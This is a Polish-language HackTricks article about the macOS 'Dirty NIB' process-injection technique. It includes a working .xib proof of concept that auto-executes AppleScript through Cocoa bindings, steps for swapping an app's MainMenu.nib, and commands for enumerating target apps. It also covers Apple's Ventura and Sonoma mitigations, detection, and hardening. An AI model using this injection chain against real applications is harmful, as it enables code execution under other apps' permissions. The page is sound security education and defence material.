# <span class="translation-source-anchor" id="macos-dirty-nib"></span>Brudny NIB w macOS

{{#include ../../../banners/hacktricks-training.md}}

Brudny NIB polega na nadużywaniu plików Interface Builder (.xib/.nib) w podpisanym pakiecie aplikacji macOS w celu wykonania logiki kontrolowanej przez atakującego w procesie docelowym, a tym samym odziedziczenia jego uprawnień i pozwoleń TCC. Technika ta została pierwotnie opisana przez xpn (MDSec), a następnie uogólniona i znacznie rozszerzona przez Sector7, który omówił również mechanizmy ochronne Apple w macOS 13 Ventura i macOS 14 Sonoma.<sup>[[1]](#references)[[2]](#references)</sup> Informacje wprowadzające i szczegółowe analizy można znaleźć w źródłach na końcu.

> W skrócie
> • Przed macOS 13 Ventura: zastąpienie pliku MainMenu.nib w pakiecie (lub innego pliku nib ładowanego podczas uruchamiania) mogło niezawodnie umożliwić wstrzyknięcie do procesu, a często także eskalację uprawnień.  
> • Od macOS 13 (Ventura), a po usprawnieniach także w macOS 14 (Sonoma): dokładna weryfikacja przy pierwszym uruchomieniu, ochrona pakietu, ograniczenia uruchamiania (Launch Constraints) oraz nowe uprawnienie TCC „Zarządzanie aplikacjami” w dużej mierze zapobiegają modyfikowaniu plików nib po uruchomieniu przez niepowiązane aplikacje. Ataki mogą być nadal możliwe w szczególnych przypadkach (np. gdy narzędzia tego samego dewelopera modyfikują jego własne aplikacje albo gdy użytkownik przyzna terminalom uprawnienie do zarządzania aplikacjami lub pełny dostęp do dysku).

## <span class="translation-source-anchor" id="what-are-nibxib-files"></span>Czym są pliki NIB/XIB

Pliki nib (skrót od NeXT Interface Builder) to serializowane grafy obiektów interfejsu użytkownika wykorzystywane przez aplikacje AppKit. Współczesny Xcode przechowuje edytowalne pliki XML .xib, które podczas kompilacji są przekształcane w pliki .nib. Typowa aplikacja ładuje główny interfejs za pomocą `NSApplicationMain()`, która odczytuje klucz `NSMainNibFile` z pliku Info.plist aplikacji i tworzy graf obiektów w czasie wykonywania.

Najważniejsze elementy umożliwiające atak:
- Ładowanie NIB tworzy instancje dowolnych klas Objective‑C bez wymogu zgodności z NSSecureCoding (mechanizm ładowania nib firmy Apple używa w zastępstwie `init`/`initWithFrame:`, gdy metoda `initWithCoder:` nie jest dostępna).
- Cocoa Bindings można wykorzystać do wywoływania metod podczas tworzenia instancji z plików nib, w tym do łańcuchów wywołań niewymagających interakcji użytkownika.


## <span class="translation-source-anchor" id="dirty-nib-injection-process-attacker-view"></span>Proces wstrzykiwania brudnego NIB (z perspektywy atakującego)

Klasyczny przebieg sprzed Ventury:
1) Utwórz złośliwy plik .xib
- Dodaj obiekt `NSAppleScript` (lub inne klasy „gadżetów”, takie jak `NSTask`).
- Dodaj obiekt `NSTextField`, którego tytuł zawiera ładunek (np. AppleScript lub argumenty polecenia).
- Dodaj co najmniej jeden obiekt `NSMenuItem` połączony za pomocą wiązań z metodami wywoływanymi na obiekcie docelowym.

2) Automatyczne wyzwolenie bez kliknięć użytkownika
- Użyj wiązań, aby ustawić obiekt docelowy i selektor elementu menu, a następnie wywołaj prywatną metodę `_corePerformAction`, dzięki czemu akcja uruchomi się automatycznie po załadowaniu pliku nib. Eliminuje to konieczność kliknięcia przycisku przez użytkownika.

Minimalny przykład łańcucha automatycznego wyzwalania w pliku .xib (skrócony dla przejrzystości):
```xml
<objects>
  <customObject id="A1" customClass="NSAppleScript"/>
  <textField id="A2" title="display dialog \"PWND\""/>
  <!-- Menu item that will call -initWithSource: on NSAppleScript with A2.title -->
  <menuItem id="C1">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="initWithSource:"/>
      <binding name="Argument" destination="A2" keyPath="title"/>
    </connections>
  </menuItem>
  <!-- Menu item that will call -executeAndReturnError: on NSAppleScript -->
  <menuItem id="C2">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="executeAndReturnError:"/>
    </connections>
  </menuItem>
  <!-- Triggers that auto‑press the above menu items at load time -->
  <menuItem id="T1"><connections><binding keyPath="_corePerformAction" destination="C1"/></connections></menuItem>
  <menuItem id="T2"><connections><binding keyPath="_corePerformAction" destination="C2"/></connections></menuItem>
</objects>
```
Pozwala to na dowolne wykonywanie AppleScript w procesie docelowym podczas ładowania pliku nib.<sup>[[1]](#references)</sup> Bardziej zaawansowane łańcuchy mogą:
- Twórz instancje dowolnych klas AppKit (np. `NSTask`) i wywołuj metody bez argumentów, takie jak `-launch`.
- Wywołuj dowolne selektory z argumentami obiektowymi za pomocą opisanego wyżej triku z wiązaniem.
- Załaduj AppleScriptObjC.framework, aby uzyskać dostęp do Objective‑C, a nawet wywoływać wybrane API języka C.
- W starszych systemach, które nadal zawierają Python.framework, uzyskaj dostęp do Pythona, a następnie użyj `ctypes`, aby wywoływać dowolne funkcje C (badania Sector7).<sup>[[2]](#references)</sup>

3) Zastąp plik nib aplikacji
- Skopiuj target.app do lokalizacji z prawem zapisu, zastąp np. `Contents/Resources/MainMenu.nib` złośliwym plikiem nib i uruchom target.app. Przed Venturą, po jednorazowej weryfikacji Gatekeepera kolejne uruchomienia obejmowały jedynie pobieżne sprawdzanie podpisu, więc zasoby niewykonywalne (takie jak pliki .nib) nie były ponownie weryfikowane.

Przykładowy ładunek AppleScript do widocznego testu:
```applescript
set theDialogText to "PWND"
display dialog theDialogText
```


## <span class="translation-source-anchor" id="modern-macos-protections-venturamontereysonomasequoia"></span>Nowoczesne zabezpieczenia macOS (Ventura/Monterey/Sonoma/Sequoia)

Apple wprowadziło kilka systemowych zabezpieczeń, które znacznie ograniczają możliwość wykorzystania Dirty NIB w nowoczesnym macOS:<sup>[[2]](#references)</sup>
- Weryfikacja dogłębna przy pierwszym uruchomieniu i ochrona pakietów (macOS 13 Ventura)
  - Przy pierwszym uruchomieniu dowolnej aplikacji (objętej kwarantanną lub nie) dogłębne sprawdzenie podpisu obejmuje wszystkie zasoby pakietu. Następnie pakiet zostaje zabezpieczony: jego zawartość mogą modyfikować tylko aplikacje tego samego dewelopera (lub aplikacje, którym dana aplikacja wyraźnie na to zezwala). Inne aplikacje muszą uzyskać nowe uprawnienie TCC „Zarządzanie aplikacjami”, aby zapisywać dane w pakiecie innej aplikacji.
- Ograniczenia uruchamiania (macOS 13 Ventura)
  - Aplikacji dołączonych do systemu/od Apple nie można skopiować w inne miejsce i uruchomić; uniemożliwia to metodę „skopiuj do /tmp, zmodyfikuj, uruchom” w przypadku aplikacji systemowych.
- Ulepszenia w macOS 14 Sonoma
  - Apple wzmocniło zabezpieczenie „Zarządzanie aplikacjami” i naprawiło znane obejścia (np. CVE‑2023‑40450) opisane przez Sector7. Python.framework usunięto wcześniej (w macOS 12.3), co przerwało niektóre łańcuchy eskalacji uprawnień.
- Zmiany w Gatekeeperze/kwarantannie
  - Szersze omówienie Gatekeepera, pochodzenia plików i zmian w procesie oceny, które wpłynęły na tę technikę, znajdziesz na stronie wskazanej poniżej.

> Praktyczne konsekwencje
> • W systemie Ventura i nowszych zasadniczo nie można modyfikować pliku .nib aplikacji innej firmy, chyba że proces ma uprawnienie „Zarządzanie aplikacjami” lub jest podpisany tym samym identyfikatorem Team ID co aplikacja docelowa (np. narzędzia deweloperskie).  
> • Przyznanie powłokom/terminalom uprawnienia „Zarządzanie aplikacjami” lub „Pełny dostęp do dysku” w praktyce ponownie otwiera tę powierzchnię ataku dla wszystkiego, co może wykonywać kod w kontekście danego terminala.


### <span class="translation-source-anchor" id="addressing-launch-constraints"></span>Przeciwdziałanie ograniczeniom uruchamiania

Od systemu Ventura ograniczenia uruchamiania blokują uruchamianie wielu aplikacji Apple z lokalizacji innych niż domyślna. Jeśli korzystasz z procedur sprzed Ventury, takich jak kopiowanie aplikacji Apple do katalogu tymczasowego, modyfikowanie `MainMenu.nib` i jej uruchamianie, spodziewaj się, że nie zadziała to w wersji >= 13.0.


## <span class="translation-source-anchor" id="enumerating-targets-and-nibs-useful-for-research--legacy-systems"></span>Wyszukiwanie celów i plików nib (przydatne w badaniach / starszych systemach)

- Znajdź aplikacje, których interfejs użytkownika jest oparty na plikach nib:
```bash
find /Applications -maxdepth 2 -name Info.plist -exec sh -c \
  'for p; do if /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" >/dev/null 2>&1; \
   then echo "[+] $(dirname "$p") uses NSMainNibFile=$( /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" )"; fi; done' sh {} +
```
- Znajdź potencjalne zasoby nib w pakiecie:
```bash
find target.app -type f \( -name "*.nib" -o -name "*.xib" \) -print
```
- Dokładnie zweryfikuj podpisy kodu (weryfikacja zakończy się niepowodzeniem, jeśli zmodyfikowano zasoby i nie podpisano ich ponownie):
```bash
codesign --verify --deep --strict --verbose=4 target.app
```

> Uwaga: We współczesnym macOS ochrona pakietów/TCC zablokuje również próby zapisu do pakietu innej aplikacji bez odpowiednich uprawnień.


## <span class="translation-source-anchor" id="detection-and-dfir-tips"></span>Wskazówki dotyczące wykrywania i analizy kryminalistycznej

- Monitorowanie integralności plików w zasobach pakietu
  - Monitoruj zmiany mtime/ctime plików `Contents/Resources/*.nib` oraz innych niewykonywalnych zasobów w zainstalowanych aplikacjach.
- Dzienniki ujednolicone i zachowanie procesów
  - Monitoruj nieoczekiwane uruchamianie AppleScript wewnątrz aplikacji GUI oraz procesy ładujące AppleScriptObjC lub Python.framework. Przykład:
    ```bash
    log stream --info --predicate 'processImagePath CONTAINS[cd] ".app/Contents/MacOS/" AND (eventMessage CONTAINS[cd] "AppleScript" OR eventMessage CONTAINS[cd] "loadAppleScriptObjectiveCScripts")'
    ```
- Oceny proaktywne
  - Regularnie uruchamiaj `codesign --verify --deep` dla kluczowych aplikacji, aby upewnić się, że zasoby pozostają nienaruszone.
- Kontekst uprawnień
  - Sprawdź, kto/co ma uprawnienie TCC „Zarządzanie aplikacjami” lub pełny dostęp do dysku (zwłaszcza terminale i agenty do zarządzania). Usunięcie tych uprawnień z powłok ogólnego przeznaczenia zapobiega łatwemu ponownemu włączeniu manipulacji w stylu Dirty NIB.


## <span class="translation-source-anchor" id="defensive-hardening-developers-and-defenders"></span>Wzmacnianie zabezpieczeń (programiści i zespoły obrony)

- Preferuj programistyczne tworzenie interfejsu lub ograniczaj to, co jest tworzone z plików nib. Unikaj umieszczania potężnych klas (np. `NSTask`) w grafach nib oraz wiązań, które pośrednio wywołują selektory na dowolnych obiektach.
- Włącz utwardzone środowisko wykonawcze z weryfikacją bibliotek (jest to już standard we współczesnych aplikacjach). Choć samo w sobie nie zapobiega wstrzykiwaniu nib, blokuje łatwe ładowanie natywnego kodu i zmusza atakujących do korzystania wyłącznie z ładunków skryptowych.
- Nie żądaj ani nie polegaj na szerokich uprawnieniach do zarządzania aplikacjami w narzędziach ogólnego przeznaczenia. Jeśli MDM wymaga uprawnień do zarządzania aplikacjami, odseparuj ten kontekst od powłok obsługiwanych przez użytkowników.
- Regularnie weryfikuj integralność pakietu aplikacji i zadbaj, by mechanizmy aktualizacji samodzielnie naprawiały jego zasoby.


## <span class="translation-source-anchor" id="related-reading-in-hacktricks"></span>Powiązane materiały w HackTricks

Dowiedz się więcej o Gatekeeperze, kwarantannie i zmianach proweniencji, które wpływają na tę technikę:

{{#ref}}
../macos-security-protections/macos-gatekeeper.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [xpn – DirtyNIB (oryginalny opis z przykładem z Pages)](https://blog.xpnsec.com/dirtynib/)
- [2] [Sector7 – Uwidacznianie wstrzykiwania do procesów: wykorzystywanie wszystkich aplikacji macOS za pomocą plików nib (5 kwietnia 2024 r.)](https://sector7.computest.nl/post/2024-04-bringing-process-injection-into-view-exploiting-all-macos-apps-using-nib-files/)

{{#include ../../../banners/hacktricks-training.md}}
